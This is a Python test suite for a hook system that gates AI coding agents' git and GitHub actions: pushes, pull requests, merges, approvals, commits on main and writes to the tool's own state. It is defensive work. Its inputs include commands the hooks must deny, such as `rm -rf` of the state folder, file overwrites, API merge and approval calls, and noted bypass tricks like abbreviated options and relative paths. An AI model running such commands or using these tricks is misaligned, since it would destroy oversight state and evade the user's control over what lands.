    def requested(self, title, body):
        import land
        seen = []
        with tempfile.TemporaryDirectory() as tmp:
            path = pathlib.Path(tmp) / "pr.md"
            path.write_text(body)
            with unittest.mock.patch.object(land.steward, "advance", side_effect=lambda cwd, request, caller, **_: seen.append(request) or
                                            steward.Result(model.Plan((), model.Describe(request.problems)), [], None, None)), \
                    contextlib.redirect_stdout(io.StringIO()):
                land.main(["--session", "claude:s", "next", "--title", title, "--body-file", str(path)])
        return seen[0]

    def test_next_applies_guards_text_rules_and_keeps_the_preview_request_its_own(self):
        self.assertEqual(self.requested("feat(app): add x", "## Why\nw\n\n## Scope\ns\n").problems, ())
        refused = ("Use --shot or --no-preview for the reserved preview request.",)
        self.assertEqual(self.requested("feat(app): add x", "## Scope\ns\n\n<!-- land:preview-request v1 untrusted -->\n").problems, refused)
        self.assertEqual(self.requested("feat(app): add x", "## Scope\ns\n\n  <!-- land:preview-request v1 untrusted -->\n").problems[-1:], refused)

    def test_no_option_is_abbreviated_so_the_hook_reads_each_by_its_name(self):
        """Review finding 3: argparse would take `--pus` for `--push` and `--sess` for `--session`."""
        import land
        for argv in (["next", "--pus"], ["--sess", "claude:x", "next"], ["status", "--held"]):
            with self.assertRaises(SystemExit), contextlib.redirect_stderr(io.StringIO()):
                land.parser().parse_args(argv)


def write(kind, push=False):
    return commands.Write(kind, "cmd", "/w", push)


AT_MAIN = commands.Checkout("/w", "main", "main", None)
AT_MAIN_LOCAL_MERGE = commands.Checkout("/w", "main", "main", "local-merge")
AT_BRANCH = commands.Checkout("/w", "feat-x", "main", None)
AT_NO_ORIGIN = commands.Checkout("/w", "main", None, None)


class DenyTable(unittest.TestCase):
    """hooks.deny_reason row by row: (kind, active, checkout, autonomous, subagent, may_push) -> denied by which text."""

    def reason(self, kind, active=False, checkout=None, autonomous=False, subagent=False, may_push=False, push=False):
        return hooks.deny_reason(write(kind, push), active, checkout, autonomous, subagent, may_push, "commit")

    def test_every_row(self):
        K = commands.WriteKind
        rows = [
            (K.STATE, False, None, "written by its hook and CLI only"), (K.STATE, True, None, "written by its hook and CLI only"),
            (K.APPROVE, False, None, "No agent approves"), (K.APPROVE, True, None, "No agent approves"),
            (K.GATE, False, None, "only the user changes"), (K.GATE, True, None, "only the user changes"),
            (K.LAND_SETUP, False, None, None), (K.LAND_SETUP, True, None, None),
            (K.COMMIT, False, AT_MAIN, "commit on main, the default branch"), (K.COMMIT, True, AT_MAIN, "This would commit on main"),
            (K.COMMIT, False, AT_BRANCH, None), (K.COMMIT, True, AT_BRANCH, None), (K.COMMIT, False, None, None), (K.COMMIT, False, AT_NO_ORIGIN, None),
            (K.COMMIT, False, AT_MAIN_LOCAL_MERGE, "commit on main, the default branch"), (K.COMMIT, True, AT_MAIN_LOCAL_MERGE, None),
            (K.FAST_FORWARD, False, AT_MAIN, OUTSIDE), (K.FAST_FORWARD, False, AT_MAIN_LOCAL_MERGE, None), (K.FAST_FORWARD, True, AT_MAIN_LOCAL_MERGE, None),
            (K.PUSH, False, None, OUTSIDE), (K.PUSH, True, None, f"run `{CLI} next` instead of `cmd`"),
            (K.PR_CREATE, False, None, OUTSIDE), (K.PR_CREATE, True, None, f"run `{CLI} next` instead of `cmd`"),
            (K.PR_MERGE, False, None, "Nothing merges a pull request by hand"), (K.PR_MERGE, True, None, "Nothing merges a pull request by hand"),
            (K.PR_WRITE, False, None, None), (K.PR_WRITE, True, None, f"run `{CLI} next` instead of `cmd`"),
            (K.LAND_NEXT, False, None, "does not land work"), (K.LAND_NEXT, True, None, None),
        ]
        for kind, active, co, expected in rows:
            got = self.reason(kind, active, co)
            if expected is None:
                self.assertIsNone(got, (kind, active, co))
            else:
                self.assertIn(expected, got or "", (kind, active, co))
        self.assertIn(OUTSIDE, self.reason(K.PR_MERGE))
        self.assertIn(TRIGGERS, self.reason(K.PUSH))

    def test_setup_apply_is_the_users_in_a_run_and_next_is_the_leads_with_the_users_push_word(self):
        K = commands.WriteKind
        self.assertIn("only the user does", self.reason(K.LAND_SETUP, autonomous=True))
        self.assertIn("Only the session that owns the landing", self.reason(K.LAND_NEXT, active=True, subagent=True))
        self.assertIn('they said "commit"', self.reason(K.LAND_NEXT, active=True, push=True))
        self.assertIsNone(self.reason(K.LAND_NEXT, active=True, push=True, may_push=True))


class ModeMarker(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        patcher = unittest.mock.patch.dict(os.environ, {"LAND_HOME": self.tmp.name})
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_enter_replaces_an_ended_landing_but_keeps_a_waiver_said_after_it(self):
        mode.enter("claude", "s", model.Entry("ship it", "t0"))
        mode.bind("claude", "s", REF, model.PRClass.PENDING)
        mode.finish("claude", "s", model.Outcome.MERGED, REF)
        mode.record_bypass("claude", "s", model.Bypass("這次不用給我 review", "t1"))
        m = mode.enter("claude", "s", model.Entry("merge it", "t2"))
        self.assertEqual(m, model.Mode(entry=model.Entry("merge it", "t2"), bypass=model.Bypass("這次不用給我 review", "t1")))
        bound = mode.bind("claude", "s", model.PRRef(SITE, 13), model.PRClass.PENDING)
        self.assertEqual(bound.bypass, model.Bypass("這次不用給我 review", "t1", model.PRRef(SITE, 13)))

    def test_a_waiver_binds_to_the_landing_in_flight_and_is_never_rebound(self):
        mode.enter("claude", "s", model.Entry("ship it", "t0"))
        mode.bind("claude", "s", REF, model.PRClass.HELD)
        self.assertEqual(mode.record_bypass("claude", "s", model.Bypass("skip my review this time", "t1")).bypass.pr, REF)
        self.assertEqual(mode.record_bypass("claude", "s", model.Bypass("這次不用給我 review", "t2")).bypass,
                         model.Bypass("skip my review this time", "t1", REF))
        self.assertIsNone(mode.leave("claude", "s").bypass)

    def test_land_mode_is_a_landing_in_flight_or_an_autonomous_run_in_a_gated_repo_unless_the_user_said_off(self):
        entered = model.Mode(entry=model.Entry("commit", "t"))
        self.assertTrue(mode.active(entered, False))
        self.assertTrue(mode.active(model.Mode(pr=REF), False))
        self.assertFalse(mode.active(model.Mode(), False))
        self.assertTrue(mode.active(model.Mode(), True))
        self.assertTrue(mode.active(model.Mode(pr=REF, outcome=model.Outcome.MERGED), True))
        self.assertFalse(mode.active(model.Mode(outcome=model.Outcome.OFF), True))
        self.assertFalse(mode.active(model.Mode(entry=model.Entry("commit", "t"), outcome=model.Outcome.LOCAL), False))

    def test_a_finish_leaves_a_landing_or_waiver_the_user_started_since(self):
        """Fix review: a `next` that read an empty marker ends after the user entered a new landing with a waiver."""
        started = mode.load("claude", "s")
        mode.enter("claude", "s", model.Entry("ship it", "t1"))
        mode.record_bypass("claude", "s", model.Bypass("這次不用給我 review", "t1"))
        self.assertFalse(mode.finish("claude", "s", model.Outcome.NOTHING, None, started))
        self.assertEqual(mode.load("claude", "s"), model.Mode(entry=model.Entry("ship it", "t1"), bypass=model.Bypass("這次不用給我 review", "t1")))
        self.assertTrue(mode.finish("claude", "s", model.Outcome.LOCAL, None, mode.load("claude", "s")))
        self.assertIsNone(mode.load("claude", "s").bypass)

    def test_land_off_said_while_next_moves_to_another_pull_request_stays_off(self):
        """Review finding 7: a `next` that started before `/land off` binds nothing after it."""
        mode.enter("claude", "s", model.Entry("ship it", "t0"))
        mode.bind("claude", "s", REF, model.PRClass.PENDING)
        mode.leave("claude", "s")
        m = mode.bind("claude", "s", model.PRRef(SITE, 13), model.PRClass.PENDING)
        self.assertEqual((m.outcome, m.pr, mode.active(m, True)), (model.Outcome.OFF, REF, False))

    def test_stops_count_in_a_row_only_with_no_tool_call_between(self):
        self.assertEqual([mode.note_block("claude", "s") for _ in range(3)], [1, 2, 3])
        mode.note_activity("claude", "s")
        self.assertEqual(mode.note_block("claude", "s"), 1)


class HookHarness(unittest.TestCase):
    """The real hook runtime as a subprocess, every rule set loaded, with each skill's state in a temp folder and a clone
    of a bare `origin` whose checkout is on main. The gateway URL refuses connections, so a rule that reached the network
    would fail."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.base = base = pathlib.Path(self.tmp.name).resolve()
        self.land_home = base / "land"
        self.skills = base / "skills"
        self.env = {**os.environ, "HOOK_RUNTIME_HOME": str(base / "hook-runtime"), "LAND_HOME": str(self.land_home),
                    "AUTORUN_HOME": str(base / "autorun"), "GUARD_HOME": str(base / "guard"), "SENTINEL_HOME": str(base / "sentinel"),
                    "GATEWAY_HOME": str(base / "gateway"), "GUARD_SKILL_ROOTS": str(self.skills), "AUTORUN_SKILL_ROOTS": str(self.skills),
                    "ORCHESTRATOR_HOME": str(base / "orchestrator"), "GUARD_HEADLESS": "0", "BOT_GATEWAY_URL": "http://127.0.0.1:9",
                    "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
        for key in ("AUTORUN_RUN", "AUTORUN_DELEGATE", "HOOK_RUNTIME_DISABLE", "CURSOR_VERSION", "CLAUDE_CODE_SESSION_ID", "CODEX_THREAD_ID",
                    "BOT_TOKEN"):
            self.env.pop(key, None)
        (base / "autorun").mkdir()
        (base / "autorun" / "config.json").write_text(json.dumps({"review": False}))
        self.repo = self.clone_on_main(base / "origin.git", base / "repo")

    def git(self, *args, cwd=None):
        return subprocess.run(["git", *args], cwd=cwd or self.repo, capture_output=True, text=True, check=True, env=self.env).stdout.strip()

    def clone_on_main(self, origin, repo, config=None):
        self.git("init", "-q", "--bare", "-b", "main", str(origin), cwd=self.base)
        self.git("clone", "-q", str(origin), str(repo), cwd=self.base)
        if config:
            (repo / ".github").mkdir()
            (repo / ".github" / "land.json").write_text(json.dumps({"version": 1, **config}))
            self.git("add", "-A", cwd=repo)
        self.git("commit", "-q", "--allow-empty", "-m", "init", cwd=repo)
        self.git("push", "-q", "origin", "main", cwd=repo)
        self.git("remote", "set-head", "origin", "main", cwd=repo)
        return repo

    def hook(self, event, payload, agent="claude", session="s1", cwd=None):
        payload = {"session_id": session, "cwd": str(cwd or self.repo), **payload}
        r = subprocess.run([sys.executable, str(RUNTIME), "hook", agent, event], input=json.dumps(payload), capture_output=True, text=True,
                           env=self.env)
        self.assertEqual(r.returncode, 0, r.stderr)
        errors = self.base / "hook-runtime" / "errors.log"
        self.assertFalse(errors.exists(), errors.read_text() if errors.exists() else "")
        return json.loads(r.stdout) if r.stdout.strip() else None

    def bash(self, command, cwd=None, agent="claude", **extra):
        """("deny", reason) or ("pass", "") for a shell command."""
        out = self.hook("PreToolUse", {"tool_name": "Bash", "tool_input": {"command": command}, **extra}, agent=agent, cwd=cwd)
        if not out:
            return "pass", ""
        decision = out["hookSpecificOutput"]
        return decision["permissionDecision"], decision.get("permissionDecisionReason", "")

    def say(self, prompt, agent="claude"):
        out = self.hook("UserPromptSubmit", {"prompt": prompt}, agent=agent)
        return (out or {}).get("hookSpecificOutput", {}).get("additionalContext", "")

    def stop(self, **payload):
        return self.hook("Stop", {"last_assistant_message": "done", **payload})

    def marker(self, session="s1"):
        path = self.land_home / "sessions" / f"claude-{session}.json"
        return json.loads(path.read_text()) if path.exists() else None

    def bind(self, number=12, cls=model.PRClass.PENDING, session="s1"):
        """What `next` records when it opens or adopts a pull request for the session."""
        with unittest.mock.patch.dict(os.environ, {"LAND_HOME": str(self.land_home)}):
            return mode.bind("claude", session, model.PRRef(SITE, number), cls)

    def finish(self, outcome, number=12, session="s1"):
        with unittest.mock.patch.dict(os.environ, {"LAND_HOME": str(self.land_home)}):
            return mode.finish("claude", session, outcome, model.PRRef(SITE, number))


class CommandOracle(HookHarness):
    def test_the_command_oracle_holds_through_the_real_runtime(self):
        """SCRIPTS, EVERYDAY, and REPO_COMMANDS, outside land mode, from a clone on main: every decision is the hand-written
        label. Scripts that run git inside, read-only, sync, and no-op forms pass; pushes, pull requests, merges,
        approvals, and commits on main are denied. (A1, A18, A19)"""
        rows = [("pass", c) for c in SCRIPTS] + EVERYDAY + REPO_COMMANDS
        wrong = [(want, got, command) for want, command in rows if (got := self.bash(command)[0]) != want]
        self.assertEqual(wrong, [])


    def test_a_real_salvo_clean_room_workspace_commits_freely(self):
        """salvo's --clean-room clone sits on main with its origin removed, and the agent under test commits there. A fake
        `claude` asks the real hook runtime about its commit from the workspace salvo handed it. (A18)"""
        bindir = self.base / "bin"
        bindir.mkdir()
        decision = self.base / "salvo-decision.json"
        fake = bindir / "claude"
        fake.write_text(textwrap.dedent(f"""\
            #!{sys.executable}
            import json, os, subprocess, sys
            sys.stdin.read()
            payload = {{"session_id": "run-1", "cwd": os.getcwd(), "tool_name": "Bash", "tool_input": {{"command": "git add -A && git commit -m 'fix: the task'"}}}}
            r = subprocess.run([sys.executable, {str(RUNTIME)!r}, "hook", "claude", "PreToolUse"], input=json.dumps(payload), capture_output=True, text=True)
            branch = subprocess.run(["git", "branch", "--show-current"], capture_output=True, text=True).stdout.strip()
            remotes = subprocess.run(["git", "remote"], capture_output=True, text=True).stdout.strip()
            open({str(decision)!r}, "w").write(json.dumps({{"branch": branch, "remotes": remotes, "hook": r.stdout.strip()}}))
            print(json.dumps({{"type": "result", "is_error": False, "result": "done", "session_id": "s-1"}}), flush=True)
            """))
        fake.chmod(0o755)
        env = {**self.env, "PATH": f"{bindir}{os.pathsep}{os.environ['PATH']}"}
        subprocess.run([sys.executable, str(SALVO), "run", "--clean-room", "--out", str(self.base / "salvo-out"), "claude:m"], input="Fix the bug.",
                       capture_output=True, text=True, cwd=self.repo, env=env, timeout=120)
        seen = json.loads(decision.read_text())
        self.assertEqual((seen["branch"], seen["remotes"], seen["hook"]), ("main", "", ""))


class Rules(HookHarness):
    def test_outside_land_mode_push_pr_create_and_merge_are_denied_and_name_the_trigger_words(self):
        for command in ("git push", "git -C . push origin HEAD", "gh pr create --fill", "gh -R o/r pr merge 1 --auto",
                        "bash -c 'git push'", "gh api repos/o/r/pulls -f title=x -f head=b -f base=main",
                        "curl -X PUT https://api.github.com/repos/o/r/pulls/1/merge"):
            decision, why = self.bash(command)
            self.assertEqual(decision, "deny", command)
            self.assertIn(OUTSIDE, why)
            self.assertIn(TRIGGERS, why)

    def test_outside_land_mode_a_commit_is_denied_on_the_default_branch_only(self):
        """Denied on main; passes on a worktree branch of the same repository, on a detached worktree, from a leading cd
        or `git -C` into the worktree, in a repository with no origin, and outside any repository. (A1, A18)"""
        self.assertEqual(self.bash("git commit -m x")[0], "deny")
        worktree, detached = self.base / "wt-feature", self.base / "wt-detached"
        self.git("worktree", "add", "-q", "-b", "feature", str(worktree))
        self.git("worktree", "add", "-q", "--detach", str(detached))
        no_origin = self.base / "experiment"
        self.git("init", "-q", "-b", "main", str(no_origin), cwd=self.base)
        rows = [
            ("pass", "git commit -m x", worktree), ("pass", "git commit -m x", detached),
            ("pass", f"cd {worktree} && git commit -m x", self.repo), ("pass", f"git -C {worktree} commit -m x", self.repo),
            ("pass", f"(cd {worktree} && git commit -m x)", self.repo), ("pass", f"pushd {worktree} && git commit -m x", self.repo),
            ("deny", f"cd {self.repo} && git commit -m x", worktree), ("deny", f"git -C {self.repo} merge --ff-only feature", worktree),
            ("pass", "git add -A && git commit -qm init", no_origin), ("pass", "git commit -m x", self.base),
        ]
        self.assertEqual([(want, self.bash(command, cwd=cwd)[0], command) for want, command, cwd in rows],
                         [(want, want, command) for want, command, _ in rows])
        (no_origin / "a").write_text("a")
        self.git("add", "-A", cwd=no_origin)
        self.git("commit", "-qm", "init", cwd=no_origin)
        self.assertEqual(self.bash("git add -A && git commit -qm 'install skill'", cwd=no_origin)[0], "pass")

    def test_codex_list_form_and_its_workdir_are_read(self):
        worktree = self.base / "wt-feature"
        self.git("worktree", "add", "-q", "-b", "feature", str(worktree))
        def codex(argv, cwd, **extra):
            out = self.hook("PreToolUse", {"tool_name": "shell", "tool_input": {"command": argv, **extra}}, agent="codex", cwd=cwd)
            return out["hookSpecificOutput"]["permissionDecision"] if out else "pass"
        self.assertEqual(codex(["bash", "-lc", "git push origin main"], worktree), "deny")
        self.assertEqual(codex(["bash", "-lc", "git commit -m x"], worktree), "pass")
        self.assertEqual(codex(["git", "commit", "-m", "x"], worktree, workdir=str(self.repo)), "deny")
        self.assertEqual(codex(["git", "commit", "-m", "x"], self.repo, workdir=str(worktree)), "pass")

    def test_a_trigger_prompt_enters_land_mode_and_next_is_then_allowed(self):
        """(A2)"""
        self.assertEqual(self.bash(f"{CLI} next --title 'feat: x' --body-file pr.md")[0], "deny")
        self.assertEqual(self.say("what does this commit do"), "")
        self.assertIsNone(self.marker())
        briefing = self.say("looks good, ship it")
        self.assertIn('Land mode is on: the user said "ship it"', briefing)
        self.assertIn(f"`{CLI} next --title", briefing)
        self.assertEqual(self.marker()["entry"]["by"], "ship it")
        self.assertEqual(self.bash(f"{CLI} next --title 'feat: x' --body-file pr.md"), ("pass", ""))
        self.assertIn(f"`{CLI} next 41`", self.say("/land 41"))

    def test_in_land_mode_raw_push_pr_create_merge_and_pr_edit_point_to_next(self):
        self.say("開個 PR")
        for command in ("git push -u origin feat-x", "gh pr create --fill", "gh pr edit 12 --add-label bug", "gh pr comment 12 -b ok"):
            decision, why = self.bash(command)
            self.assertEqual((decision, f"`{CLI} next` instead of `{command}`" in why), ("deny", True), command)
        self.assertIn("Nothing merges a pull request by hand", self.bash("gh pr merge 12 --auto --squash")[1])
        self.assertNotIn(OUTSIDE, self.bash("gh pr merge 12 --auto --squash")[1])

    def test_in_land_mode_a_commit_on_the_default_branch_points_to_next_except_in_a_local_merge_repo(self):
        self.say("commit")
        self.assertIn(f"This would commit on main, the default branch. In land mode the work lands from a branch: run `{CLI} next`",
                      self.bash("git commit -m x")[1])
        local = self.clone_on_main(self.base / "skills-origin.git", self.base / "skills-repo", {"mode": "local-merge"})
        self.assertEqual(self.bash("git commit -m x", cwd=local), ("pass", ""))
        self.assertEqual(self.bash("git push origin main", cwd=local)[0], "deny")

    def test_a_local_merge_repo_fast_forwards_its_default_branch_outside_land_mode_but_never_pushes(self):
        local = self.clone_on_main(self.base / "skills-origin.git", self.base / "skills-repo", {"mode": "local-merge"})
        self.assertEqual(self.bash("git merge --ff-only feature", cwd=local), ("pass", ""))
        self.assertEqual(self.bash("git commit -m x", cwd=local)[0], "deny")
        self.assertIn(OUTSIDE, self.bash("git push origin main", cwd=local)[1])

    def test_next_push_needs_the_users_push_word(self):
        local = self.clone_on_main(self.base / "skills-origin.git", self.base / "skills-repo", {"mode": "local-merge"})
        self.say("commit this")
        self.assertIn('they said "commit this"', self.bash(f"{CLI} next --push", cwd=local)[1])
        self.assertEqual(self.bash(f"{CLI} next", cwd=local), ("pass", ""))
        self.say("ok, push it")
        self.assertEqual(self.bash(f"{CLI} next --push", cwd=local), ("pass", ""))

    def test_a_push_said_with_an_ampersand_lets_next_push_after_a_landing_no_words_started(self):
        local = self.clone_on_main(self.base / "skills-origin.git", self.base / "skills-repo", {"mode": "local-merge"})
        self.bind(122)
        self.finish(model.Outcome.MERGED, 122)
        self.assertEqual(self.bash(f"{CLI} next --push", cwd=local)[0], "deny")
        self.say("ok 都 commit & push")
        self.assertEqual(self.bash(f"{CLI} next --push", cwd=local), ("pass", ""))

    def test_before_a_pull_request_exists_the_stop_rule_asks_nothing(self):
        """A playbook entered with "build X and commit it" may still end its turn on a question. (A2, blast-radius 8)"""
        self.say("build the export, then commit")
        self.assertIsNone(self.stop(last_assistant_message="Which format should the export use?"))

    def test_the_turn_cannot_end_while_a_pull_request_is_in_flight_and_unwatched(self):
        """Blocked while open and unwatched; passes with background work, with a live land sentinel, for a subagent, held
        for review, and once the landing has an outcome. (A2)"""
        self.say("ship it")
        self.bind(12, model.PRClass.PENDING)
        out = self.stop()
        self.assertEqual(out["decision"], "block")
        self.assertIn(f"{REF.url} is pending with nothing watching it. Run `{CLI} next` and start the sentinel line", out["reason"])
        self.assertNotIn("Land mode", (self.stop(background_tasks=[{"id": "b1", "type": "shell"}]) or {}).get("reason", ""))
        self.assertIsNone(self.hook("Stop", {"agent_id": "a1"}))
        self.assertIsNone(self.hook("SubagentStop", {"agent_id": "a1"}))
        watch = subprocess.Popen([sys.executable, str(SENTINEL), "until", "--every", "20s", "--label", "land-cychien-site-12", "--session",
                                  "claude:s1", "--", "sleep", "60"], env=self.env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                 start_new_session=True)
        self.addCleanup(watch.wait)
        def stop_watch():
            with contextlib.suppress(ProcessLookupError):
                os.killpg(watch.pid, signal.SIGKILL)
        self.addCleanup(stop_watch)
        sentinel_record = self.base / "sentinel"
        for _ in range(50):
            if self.stop() is None:
                break
            time.sleep(0.1)
        self.assertIsNone(self.stop(), list(sentinel_record.rglob("*")))
        os.killpg(watch.pid, signal.SIGKILL)
        watch.wait()
        self.bind(12, model.PRClass.CI_RED)
        self.hook("PreToolUse", {"tool_name": "Read", "tool_input": {"file_path": "/x"}})
        self.assertEqual(self.stop()["reason"], f"Land mode is on and {REF.url} is ci-red. Run `{CLI} next` and do what it prints.")
        self.bind(12, model.PRClass.HELD)
        self.assertIsNone(self.stop())
        self.assertFalse(self.finish(model.Outcome.MERGED, number=11))
        self.bind(12, model.PRClass.CI_RED)
        self.assertEqual(self.stop()["decision"], "block")
        self.finish(model.Outcome.MERGED)
        self.assertIsNone(self.stop())

    def test_on_a_bot_sprite_whose_runner_takes_the_repository_the_relay_watches_instead_of_a_sentinel(self):
        self.say("ship it")
        self.bind(12, model.PRClass.PENDING)
        self.land_home.mkdir(parents=True, exist_ok=True)
        (self.land_home / "runner.json").write_text(json.dumps({"relay": "https://relay.example", "repos": {"Cychien/Site": "/w/site"}}))
        self.assertEqual(self.stop()["decision"], "block", "a laptop runner resumes no session, so it is no watch")
        box = self.base / "box" / "config.json"
        box.parent.mkdir(parents=True)
        box.write_text("{}")
        self.assertIsNone(self.stop())
        self.bind(12, model.PRClass.CI_RED)
        self.assertEqual(self.stop()["reason"], f"Land mode is on and {REF.url} is ci-red. Run `{CLI} next` and do what it prints.",
                         "the session that has the context fixes its own pull request")
        self.bind(12, model.PRClass.PENDING)
        (self.land_home / "runner.json").write_text(json.dumps({"relay": "https://relay.example", "repos": {"cychien/other": "/w/o"}}))
        self.hook("PreToolUse", {"tool_name": "Read", "tool_input": {"file_path": "/x"}})
        self.assertEqual(self.stop()["decision"], "block")

    def test_three_idle_stops_release_the_turn(self):
        self.say("ship it")
        self.bind(12, model.PRClass.CI_RED)
        self.assertEqual([(self.stop() or {}).get("decision") for _ in range(2)], ["block", "block"])
        self.assertIn("nothing watches it; the turn ends after 3 stops", self.stop()["systemMessage"])
        self.hook("PreToolUse", {"tool_name": "Read", "tool_input": {"file_path": "/x"}})
        self.assertEqual(self.stop()["decision"], "block")

    def test_land_off_ends_the_mode_and_push_is_denied_again(self):
        self.say("ship it")
        self.bind(12, model.PRClass.HELD)
        self.assertEqual(self.say("/land off"), f"Land mode is off for this session. {REF.url} stays open on GitHub; `/land 12` resumes it.")
        self.assertEqual(self.marker()["outcome"], "off")
        self.assertFalse(self.finish(model.Outcome.MERGED))
        self.assertEqual(self.marker()["outcome"], "off")
        self.assertIn(OUTSIDE, self.bash("git push")[1])
        self.assertIn(OUTSIDE, self.bash(f"{CLI} next")[1])
        self.assertIsNone(self.stop())

    def test_an_autonomous_run_is_in_land_mode_only_in_a_repository_that_ran_setup_and_land_off_ends_it(self):
        """auto mode implies land mode in a gated repo (plan decision), derived from autorun's run and the tree's config;
        `/land off` ends it inside the run too. (A4)"""
        gated = self.clone_on_main(self.base / "site-origin.git", self.base / "site", {"mode": "gated"})
        self.say("going to bed, finish the export")
        self.assertEqual(self.bash(f"{CLI} next --title 'feat: x' --body-file pr.md", cwd=gated), ("pass", ""))
        self.assertIn(f"`{CLI} next` instead of `git push`", self.bash("git push", cwd=gated)[1])
        self.assertIn(OUTSIDE, self.bash(f"{CLI} next", cwd=self.repo)[1])
        self.assertIn("only the user does", self.bash(f"{CLI} setup --apply", cwd=gated)[1])
        briefed = self.hook("UserPromptSubmit", {"prompt": "going to bed, finish the export"}, session="s2", cwd=gated)
        self.assertIn("This autonomous run is in land mode", briefed["hookSpecificOutput"]["additionalContext"])
        self.assertIsNone(self.marker("s2"))
        plain = self.hook("UserPromptSubmit", {"prompt": "going to bed, finish the export"}, session="s3")
        self.assertNotIn("land mode", plain["hookSpecificOutput"]["additionalContext"])
        self.say("/land off")
        self.assertIn(OUTSIDE, self.bash(f"{CLI} next", cwd=gated)[1])
        self.say("ship it")
        self.assertEqual(self.bash(f"{CLI} next", cwd=gated), ("pass", ""))

    def test_setup_apply_is_the_users_command_only_in_an_autonomous_run(self):
        self.assertEqual(self.bash(f"{CLI} setup --apply --check test"), ("pass", ""))
        self.say("going to bed, finish it")
        decision, why = self.bash(f"{CLI} setup --apply --check test")
        self.assertEqual(decision, "deny")
        self.assertIn("changing a repository's merge gate", why)
        self.assertIn("only the user does", why)

    def test_a_bypass_said_mid_landing_binds_to_that_pull_request_and_ends_with_it(self):
        """(A10)"""
        self.say("ship it")
        self.bind(12, model.PRClass.HELD)
        self.assertEqual(self.say("這次不用給我 review"), f"The user's review waiver (no review, no preview) is recorded for {REF.url}. `next` applies it there, and it "
                                                    "ends with that pull request. It never covers `.github/land.json` or a workflow.")
        self.assertEqual(self.marker()["bypass"]["pr"], REF.text)
        self.finish(model.Outcome.MERGED)
        self.assertNotIn("bypass", self.marker())
        self.say("ship it")
        self.assertNotIn("bypass", self.marker())

    def test_a_preview_waiver_is_kept_with_its_kind_and_a_review_waiver_widens_it(self):
        self.say("ship it")
        self.bind(12, model.PRClass.HELD)
        self.assertEqual(self.say("/no-preview"), f"The user's preview waiver (no preview; their review stays) is recorded for {REF.url}. "
                                                  "`next` applies it there, and it ends with that pull request. It never covers "
                                                  "`.github/land.json` or a workflow.")
        self.assertEqual(self.marker()["bypass"], {"phrase": "/no-preview", "at": self.marker()["bypass"]["at"], "pr": REF.text, "waives": "preview"})
        self.say("/no-review")
        self.assertEqual((self.marker()["bypass"]["phrase"], self.marker()["bypass"]["pr"], self.marker()["bypass"]["waives"]),
                         ("/no-review", REF.text, "review"))
        self.say("/no-preview")
        self.assertEqual(self.marker()["bypass"]["waives"], "review")

    def test_a_bypass_said_with_the_entry_waits_for_the_next_pull_request(self):
        self.assertIn("The user waived their review for the next pull request this session opens", self.say("ship it, 這次不用給我 review"))
        self.assertIsNone(self.marker()["bypass"]["pr"])
        self.assertEqual(self.bind(12).bypass.pr, REF)

    def test_the_agent_cannot_write_lands_state_by_file_tool_or_shell(self):
        target = self.land_home / "sessions" / "claude-s1.json"
        for tool, tool_input in (("Write", {"file_path": str(target), "content": "{}"}), ("Edit", {"file_path": str(target), "old_string": "a", "new_string": "b"}),
                                 ("apply_patch", {"input": f"*** Begin Patch\n*** Update File: {target}\n@@\n-a\n+b\n*** End Patch"})):
            out = self.hook("PreToolUse", {"tool_name": tool, "tool_input": tool_input})
            self.assertIn("written by its hook and CLI only", out["hookSpecificOutput"]["permissionDecisionReason"], tool)
        for command in (f"echo '{{}}' > {target}", f"rm -rf {self.land_home}", f"python3 -c 'open(\"{target}\", \"w\")'", f"cp /tmp/x {target}"):
            self.assertIn("written by its hook and CLI only", self.bash(command)[1], command)
        self.assertEqual(self.bash(f"cat {target}"), ("pass", ""))
        self.assertEqual(self.bash(f"LAND_HOME={self.land_home} {CLI} status"), ("pass", ""))

    def test_a_subagent_may_commit_a_fix_but_not_run_next(self):
        self.say("ship it")
        worktree = self.base / "wt-fix"
        self.git("worktree", "add", "-q", "-b", "fix", str(worktree))
        self.assertEqual(self.bash("git commit -m 'fix: x'", cwd=worktree, agent_id="a1"), ("pass", ""))
        self.assertIn("Only the session that owns the landing", self.bash(f"{CLI} next", agent_id="a1")[1])

    def test_no_agent_approves_a_pull_request_in_any_mode(self):
        """(A19)"""
        approvals = ("gh pr review 12 --approve", "gh pr review 12 -a -b lgtm", "gh api -X POST repos/o/r/pulls/12/reviews -f event=APPROVE",
                     "gh api graphql -f query='mutation { addPullRequestReview(input: {pullRequestId: \"x\", event: APPROVE}) { clientMutationId } }'")
        for moment in ("outside", "land mode", "autonomous"):
            if moment == "land mode":
                self.say("ship it")
            if moment == "autonomous":
                self.say("going to bed, finish it")
            for command in approvals:
                decision, why = self.bash(command)
                self.assertEqual(decision, "deny", (moment, command))
                self.assertIn("No agent approves a pull request", why)

    def test_the_gates_labels_are_never_an_agents_to_change(self):
        """Review finding 2: an agent's label edit is not the user's waiver, in or outside land mode."""
        for moment in ("outside", "land mode"):
            if moment == "land mode":
                self.say("ship it")
            for command in ("gh pr edit 12 --add-label land:no-review", "gh pr edit 12 --remove-label 'do not merge'"):
                self.assertEqual(self.bash(command), ("deny", hooks.LABELS_ARE_THE_GATES), (moment, command))

    def test_next_works_for_its_own_session_whatever_option_comes_first(self):
        """Review finding 3: `--session` before the verb hides nothing, and names only this session."""
        self.assertIn(OUTSIDE, self.bash(f"{CLI} --session claude:s1 next")[1])
        self.say("ship it")
        self.assertEqual(self.bash(f"{CLI} --session claude:s1 next"), ("pass", ""))
        self.assertEqual(self.bash(f"{CLI} --session=claude:other next")[1],
                         "`next` lands this session's work only: drop `--session claude:other`, or pass `--session claude:s1`.")

    def test_a_relative_path_into_lands_folder_is_a_write_and_reading_it_is_not(self):
        """Review finding 6: the shim resolves where a relative path points before it lets a call through."""
        parent = self.land_home.parent
        (self.land_home / "sessions").mkdir(parents=True)
        out = self.hook("PreToolUse", {"tool_name": "Write", "tool_input": {"file_path": "land/sessions/claude-s1.json", "content": "{}"}},
                        cwd=parent)
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")
